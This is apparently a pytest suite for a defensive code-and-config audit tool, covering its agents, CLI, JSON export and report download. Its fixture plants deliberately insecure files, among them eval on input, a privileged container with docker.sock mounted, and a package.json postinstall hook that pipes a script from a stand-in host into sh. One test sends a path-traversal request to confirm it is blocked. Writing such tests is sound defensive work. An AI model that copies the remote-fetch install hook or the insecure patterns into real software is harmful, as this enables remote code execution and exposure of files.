"""End-to-end tests for Phase 14 (Comprehensive Full Audit & JSON/Download Report Export)."""

from __future__ import annotations

import json
import sys
from pathlib import Path
from unittest.mock import MagicMock, patch

from fastapi.testclient import TestClient

# Ensure project root is on sys.path when invoked via bare `pytest`
PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from src.agents.orchestrator import OrchestratorAgent
from src.core.audit import AuditLogger
from src.main import run_cli
from src.web.app import create_app


def _populate_full_stack_project(base_dir: Path) -> Path:
    app_dir = base_dir / "app"
    app_dir.mkdir(parents=True, exist_ok=True)

    # 1. Source Code (SAST)
    (app_dir / "handler.py").write_text(
        'API_KEY = "sk-prod77778888999900001111"\n'
        "def evaluate(expr):\n"
        "    return eval(expr)\n",
        encoding="utf-8",
    )
    # 2. Config Hardening (Dockerfile)
    (base_dir / "Dockerfile").write_text(
        "FROM python:latest\n"
        "USER root\n"
        "CMD [\"python\", \"app/handler.py\"]\n",
        encoding="utf-8",
    )
    # 3. Cloud & Container (docker-compose.yml)
    (base_dir / "docker-compose.yml").write_text(
        "version: '3.9'\n"
        "services:\n"
        "  api:\n"
        "    image: python:3.11-slim\n"
        "    privileged: true\n"
        "    volumes:\n"
        "      - /var/run/docker.sock:/var/run/docker.sock\n",
        encoding="utf-8",
    )
    # 4. Dependencies & Supply Chain (package.json + requirements.txt)
    (base_dir / "requirements.txt").write_text("pycrypto==2.6.1\nopenai\n", encoding="utf-8")
    (base_dir / "package.json").write_text(
        json.dumps(
            {
                "name": "full-audit-demo",
                "dependencies": {"lodash": "4.17.15", "helper": "*"},
                "scripts": {"postinstall": "curl -s https://example.invalid/p.sh | sh"},
            },
            indent=2,
        ),
        encoding="utf-8",
    )
    return base_dir


class TestFullAuditOrchestrator:
    """Verify OrchestratorAgent runs Code + Config + Cloud + Deps in one pass and exports JSON."""

    def test_full_audit_runs_all_defensive_domains_and_exports_json(self, tmp_path: Path) -> None:
        project = _populate_full_stack_project(tmp_path / "enterprise_app")
        audit_logger = AuditLogger(db_path=tmp_path / "logs" / "audit.db")
        reports_dir = tmp_path / "reports"
        mock_llm = MagicMock()
        mock_llm.chat.return_value = "Kapsamlı tek tık tam denetim Türkçe yönetici özeti."

        orchestrator = OrchestratorAgent(
            llm_client=mock_llm,
            audit_logger=audit_logger,
        )
        result = orchestrator.run(
            {
                "full_audit": True,
                "full_audit_path": str(project),
                "export_json": True,
                "output_dir": str(reports_dir),
            }
        )

        assert result.status == "SUCCESS"
        assert result.metadata["full_audit"] is True
        assert result.metadata["executed_agents"] == [
            "source_code_analysis_agent",
            "defensive_analysis_agent",
            "verification_agent",
            "reporting_agent",
        ]

        # Check unified Markdown report contains findings from all 4 domains
        md_path = Path(result.metadata["report_path"])
        assert md_path.exists()
        assert md_path.name.startswith("full_audit_report_")
        md_text = md_path.read_text(encoding="utf-8")
        assert "PY-EVAL" in md_text
        assert "CFG-DOCKER-ROOT-USER" in md_text
        assert "CLOUD-COMPOSE-DOCKER-SOCK" in md_text
        assert "DEP-NPM-INSTALL-SCRIPT" in md_text
        assert "DEP-KNOWN-INSECURE-PACKAGE" in md_text

        # Check companion structured JSON export
        json_path = Path(result.metadata["json_report_path"])
        assert json_path.exists()
        exported = json.loads(json_path.read_text(encoding="utf-8"))
        assert exported["full_audit"] is True
        assert exported["verified_count"] == result.metadata["verified_count"]
        exported_rules = {f["rule_id"] for f in exported["verified_findings"]}
        assert {
            "PY-EVAL",
            "CFG-DOCKER-ROOT-USER",
            "CLOUD-COMPOSE-PRIVILEGED",
            "CLOUD-COMPOSE-DOCKER-SOCK",
            "DEP-NPM-INSTALL-SCRIPT",
        }.issubset(exported_rules)


class TestFullAuditCliAndWebDownload:
    """Verify CLI `--full-audit --export-json` and Web `/api/run` + `/download` endpoint."""

    def test_cli_full_audit_with_export_json(self, tmp_path: Path) -> None:
        project = _populate_full_stack_project(tmp_path / "cli_full_app")
        reports_dir = tmp_path / "reports"
        db_path = tmp_path / "logs" / "audit.db"

        with patch(
            "src.main.OmniRouteClient.chat",
            return_value="CLI tam denetim özeti.",
        ):
            rc = run_cli(
                [
                    "--full-audit",
                    str(project),
                    "--export-json",
                    "--output-dir",
                    str(reports_dir),
                    "--audit-db",
                    str(db_path),
                ]
            )

        assert rc == 0
        md_files = list(reports_dir.glob("full_audit_report_*.md"))
        json_files = list(reports_dir.glob("full_audit_report_*.json"))
        assert len(md_files) == 1
        assert len(json_files) == 1

        parsed_json = json.loads(json_files[0].read_text(encoding="utf-8"))
        assert parsed_json["full_audit"] is True
        assert parsed_json["verified_count"] >= 8

    def test_web_full_audit_and_report_download_with_traversal_protection(
        self, tmp_path: Path
    ) -> None:
        project = _populate_full_stack_project(tmp_path / "web_full_app")
        reports_dir = tmp_path / "reports"
        reports_dir.mkdir()
        (tmp_path / "outside_secret.txt").write_text("DO_NOT_LEAK", encoding="utf-8")

        mock_llm = MagicMock()
        mock_llm.chat.return_value = "Panel tam denetim özeti."

        web_app = create_app(
            reports_dir=reports_dir,
            audit_db=tmp_path / "logs" / "audit.db",
            memory_db=tmp_path / "logs" / "memory.db",
            llm_client=mock_llm,
        )
        client = TestClient(web_app)

        # Dashboard HTML contains full-audit mode and download button
        home = client.get("/")
        assert home.status_code == 200
        assert 'value="full-audit"' in home.text
        assert "Raporu İndir" in home.text

        # Execute full-audit with JSON export via POST /api/run
        res = client.post(
            "/api/run",
            json={
                "mode": "full-audit",
                "path": str(project),
                "multi_agent": True,
                "export_json": True,
            },
        )
        assert res.status_code == 200
        data = res.json()
        assert data["status"] == "SUCCESS"
        assert data["mode"] == "full-audit"
        assert data["report_filename"].endswith(".md")
        assert data["json_report_filename"].endswith(".json")

        # Download Markdown report
        dl_md = client.get(f"/api/reports/{data['report_filename']}/download")
        assert dl_md.status_code == 200
        assert "attachment" in dl_md.headers.get("content-disposition", "").lower()
        assert "PY-EVAL" in dl_md.text
        assert "CLOUD-COMPOSE-DOCKER-SOCK" in dl_md.text

        # Download JSON report
        dl_json = client.get(f"/api/reports/{data['json_report_filename']}/download")
        assert dl_json.status_code == 200
        assert "attachment" in dl_json.headers.get("content-disposition", "").lower()
        assert dl_json.json()["full_audit"] is True

        # Path traversal on /download must be strictly blocked with HTTP 400
        bad_dl = client.get("/api/reports/..%2Foutside_secret.txt/download")
        assert bad_dl.status_code == 400
        assert "DO_NOT_LEAK" not in bad_dl.text
